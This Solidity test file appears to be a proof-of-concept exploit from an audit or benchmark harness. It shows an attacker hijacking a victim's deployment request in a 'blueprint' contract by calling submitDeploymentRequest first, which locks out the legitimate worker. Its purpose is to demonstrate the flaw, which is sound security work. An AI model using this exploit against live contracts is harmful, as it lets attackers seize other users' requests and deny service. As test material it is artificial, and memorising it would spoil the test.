// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_542_L08_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant WORKER = address(0xC0FFEE);
    address constant ATTACKER = address(0xA77AC);

    function _createRequest(address user, bytes32 pid, string memory prop) internal returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://example.com");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _createRequest(VICTIM, pid1, "proposal1");
        bytes32 req2 = _createRequest(VICTIM, pid2, "proposal2");

        // Before: legitimate worker picks up request1 successfully
        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid1, req1)
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        // Attack: attacker hijacks request2 with a zero-value call
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Verify attacker is now recorded as the worker for request2
        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, ATTACKER, "attacker not recorded as worker");

        // After: legitimate worker tries to pick up fresh request2 -> must revert
        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2)
        );
        assertFalse(okAfter, "legit pickup after attack should revert");
    }
}
